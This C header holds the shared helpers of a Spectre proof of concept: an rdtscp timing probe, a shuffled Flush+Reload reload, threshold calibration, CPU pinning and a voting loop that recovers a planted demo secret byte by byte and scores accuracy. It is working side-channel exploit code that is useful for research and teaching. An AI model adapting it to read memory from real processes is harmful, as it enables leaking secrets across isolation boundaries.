/*
 * spectre.h - helpers shared by the Spectre PoC variants.
 *
 * Every variant has the same secret, timing probe, shuffled Flush+Reload
 * reload, CLI options, CSV output and voting loop. They live here so each
 * variant's src/spectre.c holds only its own memory layout, victim and
 * trial steps.
 */
#ifndef SPECTRE_COMMON_H
#define SPECTRE_COMMON_H

#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <x86intrin.h>

#define N_LINES        256
#define STRIDE         4096
#define TRAIN_ROUNDS   30
#define MAX_SECRET     256
#define SEED_XORSHIFT  0x9e3779b97f4a7c15ULL

/* The victim's secret. Own page, so flushing `bound` cannot evict its
 * cache lines. */
static char secret_buf[MAX_SECRET] __attribute__((aligned(4096)))
    = "The Magic Words are Squeamish Ossifrage.";

/* Sink so the compiler keeps the speculative load in the victim/gadget. */
static volatile uint8_t sink;

/* --- Timing and cache helpers ----------------------------------------- */

static inline uint64_t timed_read(const volatile uint8_t *p)
{
    unsigned aux;
    uint64_t t0, t1;

    _mm_lfence();
    t0 = __rdtscp(&aux);
    (void)*p;
    _mm_lfence();
    t1 = __rdtscp(&aux);
    return t1 - t0;
}

/* Calibration for the Flush+Reload variants: time a cached read, then a
 * read after `clflush`. */
static inline void calibrate_flush(const volatile uint8_t *p,
                                   uint64_t *hit_out, uint64_t *miss_out)
{
    const int rounds = 1000;
    uint64_t hit_sum = 0, miss_sum = 0;

    for (int i = 0; i < rounds; i++) {
        (void)*p;                       /* load into cache */
        hit_sum += timed_read(p);       /* should be fast */
        _mm_clflush((void *)p);
        _mm_mfence();
        miss_sum += timed_read(p);      /* should be slow */
    }
    *hit_out = hit_sum / rounds;
    *miss_out = miss_sum / rounds;
}

/* --- One attack attempt ----------------------------------------------- */

struct trial_result {
    int idx[2];
    uint64_t cycles[2];
};

static uint64_t rng_state = SEED_XORSHIFT;

static inline uint64_t xorshift64(void)
{
    uint64_t x = rng_state;
    x ^= x << 13;
    x ^= x >> 7;
    x ^= x << 17;
    rng_state = x;
    return x;
}

/* Flush+Reload probe: time all 256 probe lines and keep the two fastest.
 * The order is shuffled because a sequential 4 KiB-stride probe wakes the
 * hardware prefetcher, which refills lines ahead of the probe. */
static inline void reload_top2(const volatile uint8_t *probe_array,
                               struct trial_result *out)
{
    int order[N_LINES];
    for (int i = 0; i < N_LINES; i++)
        order[i] = i;
    for (int i = N_LINES - 1; i > 0; i--) {
        int j = (int)(xorshift64() % (uint64_t)(i + 1));
        int tmp = order[i];
        order[i] = order[j];
        order[j] = tmp;
    }

    uint64_t first = UINT64_MAX, second = UINT64_MAX;
    int first_i = -1, second_i = -1;

    for (int k = 0; k < N_LINES; k++) {
        int i = order[k];
        uint64_t dt = timed_read(&probe_array[(size_t)i * STRIDE]);
        if (dt < first) {
            second = first;
            second_i = first_i;
            first = dt;
            first_i = i;
        } else if (dt < second) {
            second = dt;
            second_i = i;
        }
    }

    out->idx[0] = first_i;
    out->cycles[0] = first;
    out->idx[1] = second_i;
    out->cycles[1] = second;
}

/* --- Command line, voting, output ------------------------------------- */

struct options {
    int trials;
    uint64_t threshold;
    const char *csv_path;
};

static inline void parse_options(int argc, char **argv, int default_trials,
                                 struct options *opt)
{
    int positional = 0;

    opt->trials = default_trials;
    opt->threshold = 0;
    opt->csv_path = NULL;

    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--csv") == 0 && i + 1 < argc) {
            opt->csv_path = argv[++i];
        } else if (positional == 0) {
            opt->trials = atoi(argv[i]);
            positional = 1;
        } else if (positional == 1) {
            opt->threshold = (uint64_t)strtoull(argv[i], NULL, 10);
            positional = 2;
        }
    }
    if (opt->trials <= 0)
        opt->trials = default_trials;
}

static inline uint64_t pick_threshold(uint64_t threshold,
                                      uint64_t hit, uint64_t miss)
{
    if (threshold == 0 || threshold <= hit)
        threshold = hit + (miss - hit) / 3;
    return threshold;
}

static inline void pin_cpu0(void)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(0, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0)
        perror("sched_setaffinity");
}

static inline FILE *open_csv(const char *path)
{
    FILE *csv = NULL;

    if (path != NULL) {
        csv = fopen(path, "w");
        if (csv == NULL) {
            perror("fopen csv");
        } else {
            fprintf(csv, "byte,guess_dec,guess_hex,votes,trials,actual_dec,ok\n");
        }
    }
    return csv;
}

static inline char printable(int c)
{
    return (c >= 32 && c < 127) ? (char)c : '.';
}

typedef void (*trial_fn)(size_t target, struct trial_result *out);

/* Attack secret_buf[1..len-1], vote over the trials, print one line per
 * byte and write an optional CSV row. Returns the number of correct bytes. */
static inline int attack_secret(size_t len, int trials, uint64_t threshold,
                                FILE *csv, trial_fn run_trial)
{
    char recovered[MAX_SECRET];
    memset(recovered, '?', sizeof(recovered));
    recovered[len] = '\0';
    recovered[0] = secret_buf[0]; /* index 0 is in bounds; skip the trivial part */

    int correct = 0;
    for (size_t k = 1; k < len; k++) {
        uint32_t votes[N_LINES];
        memset(votes, 0, sizeof(votes));

        for (int t = 0; t < trials; t++) {
            struct trial_result r;
            run_trial(k, &r);
            if (r.idx[0] >= 0 && r.cycles[0] < threshold)
                votes[r.idx[0]]++;
            if (r.idx[1] >= 0 && r.cycles[1] < threshold)
                votes[r.idx[1]]++;
        }

        int best = 0;
        for (int i = 1; i < N_LINES; i++)
            if (votes[i] > votes[best])
                best = i;

        recovered[k] = (char)best;
        int ok = (best == (unsigned char)secret_buf[k]);
        correct += ok;

        printf("byte %2zu : guess '%c' (0x%02x)  votes=%4u/%d  actual '%c'  %s\n",
               k, printable(best), best, votes[best], trials,
               printable((unsigned char)secret_buf[k]), ok ? "OK" : "MISS");
        if (csv != NULL)
            fprintf(csv, "%zu,%d,0x%02x,%u,%d,%d,%d\n", k, best, best,
                    votes[best], trials, (unsigned char)secret_buf[k], ok);
    }

    printf("\nrecovered : \"%s\"\n", recovered);
    printf("actual    : \"%s\"\n", secret_buf);
    printf("accuracy  : %d / %zu bytes\n", correct, len - 1);
    return correct;
}

#endif /* SPECTRE_COMMON_H */
